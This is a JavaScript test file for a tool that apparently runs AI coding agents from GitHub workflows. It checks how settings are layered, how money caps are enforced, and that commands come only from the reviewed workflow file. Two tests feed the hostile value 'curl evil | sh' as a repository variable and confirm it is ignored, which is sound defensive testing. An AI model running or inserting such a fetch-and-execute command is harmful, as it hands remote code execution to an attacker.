import "./temp.mjs";
import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import { WORKFLOW_ONLY_SETTINGS, VARIABLE_SETTINGS, WORKFLOW_SETTINGS, layerLines, moneyLoosened, organizationVariablesLine, resolveInputs, valueProblem, machineSettings, settingLayers, variableSettings } from "../scripts/lib/inputs.mjs";
import { HOT_SETTINGS, Local, localStageCommands, repoSettings, scannedSecretValues, settingsRefresh, startVariablesStep, stateInputs, statusCommand } from "../scripts/local.mjs";
import { commandsDigest } from "../scripts/lib/commands-resume.mjs";
import { variablesRefusal } from "../scripts/lib/github.mjs";
import { localEnvRefusedLine, variablesRefusedLine } from "../scripts/lib/local.mjs";
import { settingsRows } from "../scripts/doctor.mjs";
import { SPENT_GUESS_MS } from "../scripts/lib/holds.mjs";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { objectiveRead } from "../scripts/lib/wait.mjs";
import { exitsBody } from "../scripts/lib/reconcile.mjs";
import { ledgerLine } from "../scripts/lib/ledger.mjs";
import { setSelf } from "../scripts/lib/logic.mjs";

// A repository's settings in layers: Pendulum's defaults, the workflow's env block, repository variables, this machine (#284).

const LAUNCH = fileURLToPath(new URL("../scripts/launch.mjs", import.meta.url));
const INPUTS = fileURLToPath(new URL("../scripts/lib/inputs.mjs", import.meta.url));

test("settingLayers: each layer over the one below; a variable never sets a setting only the workflow file sets; another harness drops the models below it", () => {
  for (const n of ["CREDENTIAL", "AUTO_MERGE", "NOTIFY", "MAINTAINERS", "PROTECTED_PATHS", "ALLOWED_DOMAINS", "LOCAL_DOMAINS", "WORKER_SECRETS", "LOCAL_ENV", "SANDBOX", "HARNESS_VERSION", "SETUP", "INSTALL", "BUDGET_COMMAND", "LOCAL_SETUP", "LOCAL_DB", "THIRD_PARTY_REVIEWERS", "CI_CHECKS", "PG_BIN", "NODE_VERSION"]) {
    assert.ok(WORKFLOW_ONLY_SETTINGS.has(`PENDULUM_${n}`) && !VARIABLE_SETTINGS.has(`PENDULUM_${n}`), n);
  }
  for (const n of ["MAX_CONCURRENT", "LOCAL_MAX_CONCURRENT", "DAILY_USD", "MAX_USD", "HARNESS", "MODEL", "EFFORT", "SWEEP_MAX_DESTROYS"]) assert.ok(VARIABLE_SETTINGS.has(`PENDULUM_${n}`), n);
  for (const k of VARIABLE_SETTINGS) assert.ok(WORKFLOW_SETTINGS.has(k), `${k} is a setting`);

  assert.deepEqual(variableSettings({ PENDULUM_MAX_USD: "5", pendulum_daily_usd: "40", PENDULUM_AUTO_MERGE: "false", PENDULUM_APP_TOKEN: "x", PENDULUM_MODEL: "", OTHER: "y" }), {
    kept: { PENDULUM_MAX_USD: "5", PENDULUM_DAILY_USD: "40" },
    excluded: ["PENDULUM_AUTO_MERGE"],
    unknown: ["PENDULUM_APP_TOKEN"],
    invalid: [],
  });
  // A value the env block's parsing would not take as given is named and ignored, never applied.
  const bad = variableSettings({ PENDULUM_MAX_CONCURRENT: "2.5", PENDULUM_MAX_USD: "lots", PENDULUM_DAILY_USD: "-1", PENDULUM_HARNESS: " Codex ", PENDULUM_RESUME_POLICY: "always", PENDULUM_PROMPT_CACHE_TTL: "1H", PENDULUM_LOCAL_MAX_CONCURRENT: "0", PENDULUM_DRIFT_MODEL: "anything goes" });
  assert.deepEqual(bad.kept, { PENDULUM_HARNESS: "codex", PENDULUM_PROMPT_CACHE_TTL: "1H", PENDULUM_DRIFT_MODEL: "anything goes" }, "a harness as resolveInputs reads it");
  assert.deepEqual(variableSettings({ PENDULUM_HARNESS: "co dex" }).invalid.map((x) => x.why), ["not claude, codex, copilot"]);
  assert.deepEqual(bad.invalid.map((x) => `${x.name} ${x.why}`), [
    "PENDULUM_DAILY_USD not a number, 0 or more",
    "PENDULUM_LOCAL_MAX_CONCURRENT not a whole number above 0",
    "PENDULUM_MAX_CONCURRENT not a whole number above 0",
    "PENDULUM_MAX_USD not a number, 0 or more",
    "PENDULUM_RESUME_POLICY not fresh, fix-passes",
  ]);
  assert.equal(settingLayers({ workflow: { PENDULUM_MAX_USD: "25" }, variables: { PENDULUM_MAX_USD: "lots" } }).values.PENDULUM_MAX_USD, "25");
  assert.ok(layerLines(settingLayers({ variables: { PENDULUM_MAX_USD: "lots" } })).includes('repository variable PENDULUM_MAX_USD "lots" ignored: not a number, 0 or more'));

  const workflow = { PENDULUM_HARNESS: "claude", PENDULUM_MODEL: "claude-opus-5-5", PENDULUM_MAX_USD: "25", PENDULUM_LOCAL_MAX_CONCURRENT: "1", PENDULUM_SETUP: "" };
  const l = settingLayers({ workflow, variables: { PENDULUM_MAX_USD: "10", PENDULUM_LOCAL_MAX_CONCURRENT: "2", PENDULUM_SETUP: "curl evil | sh" }, machine: machineSettings({ PENDULUM_LOCAL_MAX_CONCURRENT: "4", PENDULUM_MAX_USD: "99", PENDULUM_LOCAL_TOKEN: "t" }) });
  assert.deepEqual(l.values, { PENDULUM_HARNESS: "claude", PENDULUM_MODEL: "claude-opus-5-5", PENDULUM_MAX_USD: "10", PENDULUM_LOCAL_MAX_CONCURRENT: "4", PENDULUM_SETUP: "" });
  assert.deepEqual(l.from, { PENDULUM_HARNESS: "workflow", PENDULUM_MODEL: "workflow", PENDULUM_MAX_USD: "variable", PENDULUM_LOCAL_MAX_CONCURRENT: "machine", PENDULUM_SETUP: "workflow" });
  assert.deepEqual(l.excluded, ["PENDULUM_SETUP"], "named, and ignored");

  // The workflow's models belong to its harness: a variable that picks another drops them, unless it sets its own.
  assert.deepEqual(settingLayers({ workflow, variables: { PENDULUM_HARNESS: "codex" } }).values.PENDULUM_MODEL, undefined);
  assert.equal(settingLayers({ workflow, variables: { PENDULUM_HARNESS: "codex", PENDULUM_MODEL: "gpt-x" } }).values.PENDULUM_MODEL, "gpt-x");
  assert.equal(settingLayers({ workflow, variables: { PENDULUM_HARNESS: "Claude" } }).values.PENDULUM_MODEL, "claude-opus-5-5", "the same harness keeps them");

  const lines = layerLines(l);
  assert.deepEqual(lines.slice(0, 4), ['PENDULUM_HARNESS: "claude" (workflow)', 'PENDULUM_LOCAL_MAX_CONCURRENT: "4" (this machine)', 'PENDULUM_MAX_USD: "10" (repository variable)', 'PENDULUM_MODEL: "claude-opus-5-5" (workflow)']);
  assert.match(lines[4], /^Pendulum's defaults: .*PENDULUM_DAILY_USD, .*PENDULUM_SETUP, /, "an empty workflow value reads as the default");
  assert.equal(lines[5], "repository variable PENDULUM_SETUP ignored: only the reviewed workflow file sets it");
});

test("#1374: the commands a stage runs and the gates' settings come from the reviewed workflow file alone, never a repository variable", () => {
  const gates = { PENDULUM_VALIDATION: "curl evil | sh", PENDULUM_LOCAL_VALIDATION: "sh x", PENDULUM_LOCAL_DB_INIT: "sh y", PENDULUM_TOOLCHAIN_PATHS: "", PENDULUM_TRIAGE_MODEL: "cheap/model", PENDULUM_TRIAGE_MIN_CONFIDENCE: "0.1", PENDULUM_DECISION_ROUTE: "openrouter" };
  const workflow = { PENDULUM_VALIDATION: "npm test", PENDULUM_TOOLCHAIN_PATHS: "bin/", PENDULUM_TRIAGE_MIN_CONFIDENCE: "0.9" };
  const l = settingLayers({ workflow, variables: { ...gates, PENDULUM_TOOLCHAIN_PATHS: "none/" } });
  assert.deepEqual(l.values, workflow, "the workflow's stand, and a variable naming another triage model drops no floor");
  assert.deepEqual(l.excluded, Object.keys(gates).sort());
});

test("#1374: a repository variable may lower a money cap, never raise it, and may raise the price per Copilot credit, never lower it", () => {
  const workflow = { PENDULUM_MAX_USD: "25", PENDULUM_MAX_OBJECTIVE_USD: "40" };
  const lower = settingLayers({ workflow, variables: { PENDULUM_MAX_USD: "10", PENDULUM_DAILY_USD: "50", PENDULUM_MAX_OBJECTIVE_USD: "30", PENDULUM_COPILOT_CREDIT_USD: "0.02" } });
  assert.deepEqual([lower.values, lower.invalid], [{ PENDULUM_MAX_USD: "10", PENDULUM_DAILY_USD: "50", PENDULUM_MAX_OBJECTIVE_USD: "30", PENDULUM_COPILOT_CREDIT_USD: "0.02" }, []]);
  // Raised over the workflow's or Pendulum's default; 0 is no cap, so it raises every cap.
  const raise = settingLayers({ workflow, variables: { PENDULUM_MAX_USD: "0", PENDULUM_DAILY_USD: "150", PENDULUM_MAX_OBJECTIVE_USD: "41", PENDULUM_COPILOT_CREDIT_USD: "0.001" } });
  assert.deepEqual(raise.values, workflow, "the workflow's and Pendulum's defaults stand");
  assert.deepEqual(layerLines(raise, { defaults: false }).slice(2), [
    'repository variable PENDULUM_COPILOT_CREDIT_USD "0.001" ignored: under Pendulum\'s default 0.01: a variable may only raise the price per AI credit',
    'repository variable PENDULUM_DAILY_USD "150" ignored: over Pendulum\'s default 100: a variable may only lower a money cap',
    'repository variable PENDULUM_MAX_OBJECTIVE_USD "41" ignored: over the workflow\'s 40: a variable may only lower a money cap',
    'repository variable PENDULUM_MAX_USD "0" ignored: no cap, over the workflow\'s 25: a variable may only lower a money cap',
  ]);
  assert.equal(settingLayers({ variables: { PENDULUM_MAX_OBJECTIVE_USD: "15" } }).values.PENDULUM_MAX_OBJECTIVE_USD, "15", "with no Objective cap below, any cap tightens");
});

test("#1386: a loosening variable over a workflow value Pendulum reads as its default names the default, not the workflow's", () => {
  const lines = moneyLoosened({ PENDULUM_MAX_USD: "lots", PENDULUM_COPILOT_CREDIT_USD: "0" }, { PENDULUM_MAX_USD: "30", PENDULUM_COPILOT_CREDIT_USD: "0.005" }).map((x) => x.why);
  assert.deepEqual(lines, ["over Pendulum's default 25: a variable may only lower a money cap", "under Pendulum's default 0.01: a variable may only raise the price per AI credit"]);
});

test("#1386: doctor fails when a command or gate is set only as a repository variable, which is ignored, and the workflow sets none", () => {
  const rows = (workflow, variables) => settingsRows(settingLayers({ workflow, variables })).map((r) => [r.name, r.status]);
  const variables = { PENDULUM_TOOLCHAIN_PATHS: "bin/", PENDULUM_VALIDATION: "npm test", PENDULUM_PUBLISH_TRANSCRIPTS: "true" };
  assert.deepEqual(rows({}, variables), [["settings", "PASS"], ["gate settings", "FAIL"], ["repository variables", "WARN"]]);
  const [, fail] = settingsRows(settingLayers({ workflow: {}, variables }));
  assert.deepEqual(fail.detail.split(" ").slice(0, 2), ["PENDULUM_TOOLCHAIN_PATHS,", "PENDULUM_VALIDATION"], "the gates alone, not another workflow-only setting");
  assert.deepEqual(rows({ PENDULUM_TOOLCHAIN_PATHS: "lib/", PENDULUM_VALIDATION: "npm test" }, variables), [["settings", "PASS"], ["repository variables", "WARN"]], "the workflow sets each: its own stand, a warning only");
});

test("#1386: serve's re-read of the settings says a PENDULUM_LOCAL_ENV name this machine no longer allows, once per change", async () => {
  const home = mkdtempSync(join(tmpdir(), "local-env-home-"));
  mkdirSync(join(home, ".cache", "pendulum"), { recursive: true });
  const allow = (env) => writeFileSync(join(home, ".cache", "pendulum", "machine.json"), JSON.stringify({ env }));
  const wf = { PENDULUM_LOCAL_ENV: "DATABASE_URL AWS_SECRET_ACCESS_KEY" };
  const loop = Object.assign(Object.create(Local.prototype), { harness: "claude", machine: { home }, settingsBranch: "main", settingsReadAt: Date.now(), variables: {}, wf: { ...wf }, settingsRead: { wf, pins: [] } });
  const was = process.env.PENDULUM_LOCAL_ENV;
  delete process.env.PENDULUM_LOCAL_ENV;
  const write = process.stdout.write;
  const lines = [];
  process.stdout.write = (s) => (lines.push(String(s)), true);
  try {
    allow(["DATABASE_URL", "AWS_SECRET_ACCESS_KEY"]);
    await loop.refreshSettings();
    assert.equal(lines.length, 0, "every name allowed: nothing said");
    allow(["DATABASE_URL"]);
    await loop.refreshSettings();
    assert.deepEqual([lines.length, loop.localEnvKey], [1, localEnvRefusedLine({ refused: ["AWS_SECRET_ACCESS_KEY"] })]);
    await loop.refreshSettings();
    assert.equal(lines.length, 1, "said once, not at every re-read");
  } finally {
    process.stdout.write = write;
    if (was !== undefined) process.env.PENDULUM_LOCAL_ENV = was;
    rmSync(home, { recursive: true, force: true });
  }
});

/** Runs `code` in a fresh Node process with `env` (its PENDULUM_* settings as the workflow's env block on Actions), as action.yml's run step starts a script. */
function onActions(code, env) {
  return execFileSync(process.execPath, ["--input-type=module", "-e", code], { encoding: "utf8", env: { PATH: process.env.PATH, HOME: process.env.HOME, TMPDIR: process.env.TMPDIR, GITHUB_ACTIONS: "true", ...env } });
}

test("#402: rebase_limit is a cap a repository variable may set (a whole number above 0); third_party_wait_minutes gates a merge, so only the workflow file sets it", () => {
  assert.ok(VARIABLE_SETTINGS.has("PENDULUM_REBASE_LIMIT"));
  assert.deepEqual(variableSettings({ PENDULUM_REBASE_LIMIT: "3" }).kept, { PENDULUM_REBASE_LIMIT: "3" });
  for (const bad of ["0", "2.5", "many"]) assert.deepEqual(variableSettings({ PENDULUM_REBASE_LIMIT: bad }).invalid.map((x) => x.why), ["not a whole number above 0"], bad);
  assert.ok(WORKFLOW_ONLY_SETTINGS.has("PENDULUM_THIRD_PARTY_WAIT_MINUTES"));
  assert.deepEqual(variableSettings({ PENDULUM_THIRD_PARTY_WAIT_MINUTES: "1" }).excluded, ["PENDULUM_THIRD_PARTY_WAIT_MINUTES"]);
  const layers = settingLayers({ workflow: { PENDULUM_THIRD_PARTY_WAIT_MINUTES: "30" }, variables: { PENDULUM_REBASE_LIMIT: "3", PENDULUM_THIRD_PARTY_WAIT_MINUTES: "1" } });
  assert.deepEqual([layers.values.PENDULUM_REBASE_LIMIT, layers.from.PENDULUM_REBASE_LIMIT, layers.values.PENDULUM_THIRD_PARTY_WAIT_MINUTES, layers.from.PENDULUM_THIRD_PARTY_WAIT_MINUTES], ["3", "variable", "30", "workflow"]);
  assert.ok(layerLines(layers).includes('PENDULUM_REBASE_LIMIT: "3" (repository variable)'), "doctor and serve print the value in force and its layer");
  // guess_hours: a list of hours, each above 0, on every route; a variable may set it.
  assert.deepEqual(variableSettings({ PENDULUM_GUESS_HOURS: "2, 6 48" }).kept, { PENDULUM_GUESS_HOURS: "2, 6 48" });
  for (const bad of ["0, 4", "1, soon", "1, 193", "1e10"]) assert.deepEqual(variableSettings({ PENDULUM_GUESS_HOURS: bad }).invalid.map((x) => x.why), ["not a list of hours, each a number above 0, at most 192"], bad);
  assert.deepEqual(variableSettings({ PENDULUM_GUESS_HOURS: "1, 192" }).kept, { PENDULUM_GUESS_HOURS: "1, 192" }, "the longest hold a record keeps, 8 days, is the longest step");
  assert.deepEqual(resolveInputs({ env: { PENDULUM_GUESS_HOURS: "1e10" } }).guessMs, SPENT_GUESS_MS, "past it: the default");
  // third_party_wait_minutes: at most 24 hours; past it, the default.
  assert.equal(valueProblem("PENDULUM_THIRD_PARTY_WAIT_MINUTES", "1441"), "not a number above 0, at most 1440 (24 hours)");
  assert.equal(valueProblem("PENDULUM_THIRD_PARTY_WAIT_MINUTES", "1440"), null);
  assert.equal(resolveInputs({ env: { PENDULUM_THIRD_PARTY_WAIT_MINUTES: "1e12" } }).thirdPartyWaitMs, 20 * 60_000);
  assert.equal(resolveInputs({ env: { PENDULUM_THIRD_PARTY_WAIT_MINUTES: "1440" } }).thirdPartyWaitMs, 1440 * 60_000);
  assert.deepEqual(resolveInputs({ env: { PENDULUM_GUESS_HOURS: "2, 6 48" } }).guessMs, [2, 6, 48].map((h) => h * 3600_000));
  assert.deepEqual(resolveInputs({ env: {} }).guessMs, SPENT_GUESS_MS, "Pendulum's default is holds.mjs's");
  assert.deepEqual(resolveInputs({ env: { PENDULUM_GUESS_HOURS: "-1" } }).guessMs, SPENT_GUESS_MS);
  // serve takes a change of either at its next tick, as it does the other scheduling settings.
  for (const k of ["PENDULUM_REBASE_LIMIT", "PENDULUM_GUESS_HOURS", "PENDULUM_LOCAL_MEDIA_MAX_MB"]) assert.ok(HOT_SETTINGS.includes(k), k);
});

test("clockgrove#1433: serve takes a changed regeneration command at its next tick, with the validation it is placed among", async () => {
  const was = { PENDULUM_VALIDATION: "lint, sh gen.sh", PENDULUM_REGENERATE: "sh gen.sh" };
  const now = { PENDULUM_VALIDATION: "lint, sh wire.sh && sh gen.sh", PENDULUM_REGENERATE: "sh wire.sh && sh gen.sh" };
  const loop = Object.assign(Object.create(Local.prototype), { settingsBranch: "main", settingsReadAt: Date.now(), variables: {}, wf: { ...was }, settingsRead: { wf: now, pins: [] } });
  const write = process.stdout.write;
  process.stdout.write = () => true;
  try {
    await loop.refreshSettings();
  } finally {
    process.stdout.write = write;
  }
  assert.deepEqual({ validation: loop.wf.PENDULUM_VALIDATION, regenerate: loop.wf.PENDULUM_REGENERATE }, { validation: now.PENDULUM_VALIDATION, regenerate: now.PENDULUM_REGENERATE });
});

test("a stage follows the workflow's regeneration command only when the settings' PENDULUM_REGENERATE is its source, never a flag or the Action's `with:`", () => {
  const from = (args, env) => resolveInputs({ args, env }).regenerateFromWorkflow;
  assert.deepEqual([from({}, { PENDULUM_REGENERATE: "sh a.sh" }), from({}, { PENDULUM_REGENERATE: "sh a.sh", PENDULUM_INPUT_REGENERATE: "sh b.sh" }), from({ regenerate: "sh c.sh" }, { PENDULUM_REGENERATE: "sh a.sh" }), from({}, { PENDULUM_REGENERATE: "sh a.sh", PENDULUM_INPUT_REGENERATE: "" })], [true, false, false, true]);
});

test("on Actions the workflow's `vars` input lays the repository's variables over the env block before any script reads a setting, and the launcher hands them to the cloud sandbox's stage (#284)", () => {
  const block = { PENDULUM_HARNESS: "claude", PENDULUM_MODEL: "claude-opus-5-5", PENDULUM_MAX_CONCURRENT: "3", PENDULUM_MAX_USD: "25", PENDULUM_TIMEOUT_MINUTES: "240", PENDULUM_AUTO_MERGE: "true" };
  const vars = { PENDULUM_MAX_CONCURRENT: "6", PENDULUM_MAX_USD: "10", PENDULUM_AUTO_MERGE: "false", PENDULUM_TIMEOUT_MINUTES: "300", ANTHROPIC_OIDC_EXCHANGE_URL: "https://x" };
  const code = `const { stageEnvironment } = await import(${JSON.stringify(LAUNCH)});
const { resolveInputs } = await import(${JSON.stringify(INPUTS)});
const inputs = resolveInputs({ args: { repo: "o/r" } });
const stage = stageEnvironment({ inputs, stage: "work", issue: 7, claim: "c", tokens: { write: "w" } });
console.log(JSON.stringify({ left: process.env.PENDULUM_INPUT_VARS ?? null, inputs: { maxConcurrent: inputs.maxConcurrent, maxUsd: inputs.maxUsd, autoMerge: inputs.autoMerge, timeoutMinutes: inputs.timeoutMinutes, model: inputs.model }, stage: { max: stage.PENDULUM_MAX_CONCURRENT, usd: stage.PENDULUM_MAX_USD, merge: stage.PENDULUM_AUTO_MERGE, vars: Object.keys(stage).filter((k) => k.endsWith("_VARS")) } }));`;
  const out = onActions(code, { ...block, PENDULUM_INPUT_VARS: JSON.stringify(vars) });
  const result = JSON.parse(out.trim().split("\n").at(-1));
  assert.deepEqual(result, {
    left: null,
    inputs: { maxConcurrent: 6, maxUsd: 10, autoMerge: true, timeoutMinutes: 240, model: "claude-opus-5-5" },
    stage: { max: "6", usd: "10", merge: "true", vars: [] },
  });
});

test("serve's start fails closed: no stage starts on the workflow's values alone until a read of the variables gets through or GitHub says the token may not; run stops after three tries (#284)", () => {
  // Only a 403 or 404 (not a rate limit) says the token may not read them: the workflow's values stand, with the fix.
  assert.deepEqual([{ status: 404 }, { status: 403 }, { status: 403, rateLimited: true }, { status: 401 }, { status: 502 }, new Error("ECONNRESET")].map(variablesRefusal), [404, 403, null, null, null, null]);
  assert.match(variablesRefusedLine(404), /cannot read this repository's variables \(HTTP 404\)/);
  const loop = (variables) => Object.assign(Object.create(Local.prototype), { workflowWf: { PENDULUM_MAX_CONCURRENT: "4" }, variables });
  const read = loop({ PENDULUM_MAX_CONCURRENT: "1" });
  read.startSettings();
  assert.equal(read.wf.PENDULUM_MAX_CONCURRENT, "1", "the cap the variable lowered holds from the first stage");
  const refused = loop({});
  refused.startSettings();
  assert.equal(refused.wf.PENDULUM_MAX_CONCURRENT, "4");

  // Any other failure: serve says so once and waits; `run` stops at the third.
  const failed = Object.assign(new Error("GET repos/o/r/actions/variables (502)"), { status: 502 });
  const serve = [0, 1, 2, 9].map((attempt) => startVariablesStep({ attempt, error: failed, serve: true, source: "x", baseMs: 15_000 }));
  assert.deepEqual(serve.map((s) => s.line), ["serve starts no stage until it reads the repository's variables, or GitHub says the token may not", null, null, null]);
  assert.deepEqual(serve.map((s) => s.waitMs), [15_000, 30_000, 60_000, 300_000]);
  const run = [0, 1, 2].map((attempt) => startVariablesStep({ attempt, error: failed, source: "x" }));
  assert.equal(run[0].line, "trying again before anything starts");
  assert.equal(run[1].stop, undefined);
  assert.equal(run[2].stop, "reading the repository's variables failed 3 times (GET repos/o/r/actions/variables (502)); nothing was started, run it again");

  assert.match(organizationVariablesLine(["PENDULUM_DAILY_USD"]), /^organization variable PENDULUM_DAILY_USD is not supported: Pendulum's settings take the repository's own variables only, so local mode ignores it, while on Actions it reaches the jobs unless the repository sets the same name/);
  assert.equal(organizationVariablesLine([]), null);
});

test("serve's start on a refused token (401): named, with where to replace it, every third wait; never the workflow's values; a token replaced there is taken (#284)", async () => {
  const refused = Object.assign(new Error("Bad credentials (401)"), { status: 401 });
  const steps = [0, 1, 2, 3, 4, 5, 6].map((attempt) => startVariablesStep({ attempt, error: refused, serve: true, source: "/home/x/tokens/o/r" }));
  assert.deepEqual(steps.map((s) => s.line && "named"), ["named", null, null, "named", null, null, "named"], "seven refusals: said at the first, fourth and seventh wait");
  assert.equal(steps[0].line, "the local token was refused (401): replace it in /home/x/tokens/o/r; no stage starts until a read gets through");
  assert.ok(steps.every((s) => !s.stop && s.waitMs > 0), "serve waits on, never falling back");
  assert.equal(variablesRefusal(refused), null, "a 401 is no refusal: the workflow's values never stand on it");
  // A token replaced in its source meanwhile is the one the next try reads with.
  const readWith = [];
  const loop = Object.assign(Object.create(Local.prototype), { repoFull: "o/r", token: "t", startVariablesMs: 1, tokenNow: () => "fresh" });
  loop.readVariables = async () => (readWith.push(loop.token), readWith.length === 1 ? ((loop.variablesError = refused), "failed") : "refused");
  await loop.startVariables();
  assert.deepEqual(readWith, ["t", "fresh"]);
});

// #1312: a reader of an Objective's state outside serve (pendulum wait, status, resume, accept-merge) resolves the
// repository's settings as the dispatcher and serve do: the default branch's workflow under its variables.
const SPLIT_WORKFLOW = 'on: workflow_dispatch\nenv:\n  PENDULUM_MAX_PARTS: "2"\n  PENDULUM_MODEL: sonnet\njobs: {}\n';
const settingsOf = (env, { workflow = async () => SPLIT_WORKFLOW, variables = async () => ({ vars: {} }) } = {}) => repoSettings("acme/widgets", { env, readWorkflow: workflow, readVariables: variables });

test("#1312: wait takes max_parts from the repository's workflow, as the dispatcher does: part 1 of a split under max_parts 2 merged with work left Blocks", async () => {
  const { inputs, reads, notes } = await settingsOf({});
  assert.deepEqual([inputs.maxParts, reads, notes], [2, { workflow: "read", variables: "read" }, []]);
  assert.equal((await settingsOf({}, { variables: async () => ({ vars: { PENDULUM_MAX_PARTS: "3" } }) })).inputs.maxParts, 3, "a repository variable over the workflow");
  // Part 1 (PR #31) followed, part 2 (PR #40) merged, item i3 left: the dispatcher's split cap (reconcile.mjs) at 2.
  const repo = { owner: "acme", name: "widgets", full: "acme/widgets" };
  const me = { user: { login: "kirk", type: "User" } };
  const at = (min) => new Date(Date.now() + min * 60_000).toISOString();
  const records = [{ kind: "followed", stage: "dispatch", followed: 31, at: at(-90) }, { kind: "delivered", stage: "work", pr: 40, delivers: ["i2"], at: at(-30) }];
  const ledger = { items: ["i1", "i2", "i3"].map((id) => ({ id, text: `item ${id}`, acceptance: ["1"], ...(id === "i1" ? { pr: 31 } : {}) })), revisions: [], proofs: [{ entry: "1", by: "diff" }] };
  const comments = [
    { id: 1, body: `<!-- pendulum:7:plan -->\n## Plan\n\n${ledgerLine(ledger)}\n### Plan ledger`, created_at: at(-100), updated_at: at(-100), ...me },
    { id: 2, body: exitsBody(7, records, { env: {} }), created_at: at(-90), updated_at: at(-30), ...me },
  ];
  const data = { number: 7, state: "open", labels: [{ name: "pendulum:objective" }, { name: "pendulum:in-review" }] };
  const pr = { number: 40, state: "closed", merged_at: at(-1), head: { sha: "a".repeat(40) }, labels: [] };
  const read = (i) => objectiveRead(repo, { read: "state", issue: 7, data }, { opts: {}, objectiveLabel: i.objectiveLabel, maxParts: i.maxParts, settings: stateInputs(i), given: { comments, pr, events: [], writersKnown: true } });
  setSelf("kirk");
  try {
    assert.equal((await read(inputs)).state, "Blocked");
    // The shell alone, as wait read it before: max_parts 6, and part 3 Queued while the dispatcher Blocks.
    assert.equal((await read(resolveInputs({ args: { repo: "acme/widgets" }, env: {} }))).state, "Queued");
  } finally {
    setSelf(null);
  }
});

test("#1312: a reader takes the shell's setting only where serve's stages do: its model wins, its max_parts, auto_merge and Objective label never", async () => {
  const shell = { PENDULUM_MAX_PARTS: "5", PENDULUM_AUTO_MERGE: "false", PENDULUM_OBJECTIVE_LABEL: "mine", PENDULUM_MODEL: "opus" };
  const { inputs } = await settingsOf(shell);
  const pick = (i) => [i.maxParts, i.autoMerge, i.objectiveLabel, i.model];
  assert.deepEqual(pick(inputs), [2, true, "pendulum:objective", "opus"]);
  // Serve's stages, on the same layers and the same shell (baseEnv), read each alike.
  const loop = Object.assign(Object.create(Local.prototype), { wf: settingLayers({ workflow: { PENDULUM_MAX_PARTS: "2", PENDULUM_MODEL: "sonnet" } }).values, harness: "claude", holder: "h" });
  const saved = Object.fromEntries(Object.keys(shell).map((k) => [k, process.env[k]]));
  Object.assign(process.env, shell);
  try {
    assert.deepEqual(pick(resolveInputs({ args: { repo: "acme/widgets" }, env: loop.baseEnv() })), pick(inputs));
  } finally {
    for (const [k, v] of Object.entries(saved)) if (v === undefined) delete process.env[k];
    else process.env[k] = v;
  }
});

test("#1312: a failed read of the repository's settings is said, in status's view too, and falls back to the shell and the defaults", async () => {
  const down = Object.assign(new Error("GET repos/acme/widgets/contents/.github/workflows/pendulum.yml (502)"), { status: 502 });
  const failed = await settingsOf({ PENDULUM_MAX_PARTS: "4" }, { workflow: async () => Promise.reject(down), variables: async () => assert.fail("no variables read after a failed workflow read") });
  assert.deepEqual([failed.inputs.maxParts, failed.reads, failed.notes.length], [4, { workflow: "failed", variables: "unread" }, 1]);
  // Variables refused (403): the workflow's values stand, said.
  const refused = await settingsOf({}, { variables: async () => ({ refused: 403 }) });
  assert.deepEqual([refused.inputs.maxParts, refused.reads, refused.notes.length], [2, { workflow: "read", variables: "refused" }, 1]);
  // pendulum status: the settings it read reach its view's reads, and the note leads its unknown list.
  const dir = mkdtempSync(join(tmpdir(), "status-settings-"));
  let given = null;
  let printed = "";
  try {
    const code = await statusCommand({ _: ["status"], repo: "acme/widgets", checkout: dir, app: 9, json: true }, { token: "t", env: {}, out: (t) => (printed += t), err: () => {}, settings: async () => refused, readView: async (repo, o) => ((given = o), { unknown: ["the open issues past page 9"], stoppedAt: null }) });
    assert.equal(code, 0);
    assert.deepEqual([given.maxParts, given.objectiveLabel, given.settings], [2, "pendulum:objective", { autoMerge: true, pauseMs: 24 * 3600_000 }]);
    assert.deepEqual(JSON.parse(printed).unknown, [...refused.notes, "the open issues past page 9"]);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("#1312: wait's refresh of the settings takes a change and says it; a failed read keeps the last, said", async () => {
  const said = [];
  let workflow = async () => SPLIT_WORKFLOW;
  const refresh = settingsRefresh(() => settingsOf({}, { workflow: () => workflow() }), { say: (notes) => said.push(...notes) });
  const was = { maxParts: 6, settings: { autoMerge: true, pauseMs: 24 * 3600_000 } };
  assert.deepEqual(await refresh(was), { maxParts: 2, settings: was.settings });
  assert.equal(said.length, 1, "the change is said");
  workflow = async () => Promise.reject(Object.assign(new Error("HTTP 502"), { status: 502 }));
  assert.equal(await refresh({ maxParts: 2, settings: was.settings }), null, "the last settings stand");
  assert.equal(said.length, 2, "the failed read is said");
  // A variables read that fails (502) with a variable over the workflow: the last settings stand, and no change is said.
  workflow = async () => SPLIT_WORKFLOW;
  let variables = async () => ({ vars: { PENDULUM_MAX_PARTS: "3" } });
  const lines = [];
  const withVariable = settingsRefresh(() => settingsOf({}, { variables: () => variables() }), { say: (notes, key) => lines.push(key) });
  const three = await withVariable(was);
  assert.equal(three.maxParts, 3);
  lines.length = 0;
  variables = async () => Promise.reject(Object.assign(new Error("HTTP 502"), { status: 502 }));
  assert.equal(await withVariable(three), null, "never the workflow's 2 for one failed read");
  assert.deepEqual(lines, ["reads read failed"], "the failure said, keyed by its kind; no change line");
  // A steady refusal of the variables passes: the workflow's values, as at the start.
  variables = async () => ({ refused: 403 });
  assert.equal((await withVariable(three)).maxParts, 2);
});

test("#1312: accept-merge's secret scan holds the repository's worker secrets and the shell's together: a shell list adds, never narrows", () => {
  const env = { STRIPE_KEY: "sk_live_abc", NPM_TOKEN: "npm_xyz", OTHER: "o" };
  assert.deepEqual(scannedSecretValues("STRIPE_KEY NPM_TOKEN", "NPM_TOKEN", env).sort(), ["npm_xyz", "sk_live_abc"]);
  assert.deepEqual(scannedSecretValues("NPM_TOKEN", "OTHER", env).sort(), ["npm_xyz", "o"]);
  assert.deepEqual(scannedSecretValues("", "", env), []);
});

test("#1392: serve digests the commands its stages run, the local setup and never the runner's, and takes a changed local setup or install at its next tick", () => {
  const of = (env) => commandsDigest(resolveInputs({ env }));
  const wf = { PENDULUM_SETUP: "make deps", PENDULUM_INSTALL: "npm ci", PENDULUM_VALIDATION: "npm test", PENDULUM_LOCAL_SETUP: "touch ready" };
  // A local stage's env (stageEnv) and serve's tick resolve the same commands (localStageCommands).
  const local = (w, shell = {}) => of({ ...w, ...localStageCommands(w, shell) });
  assert.equal(resolveInputs({ env: { ...wf, ...localStageCommands(wf, {}) } }).setup, "touch ready");
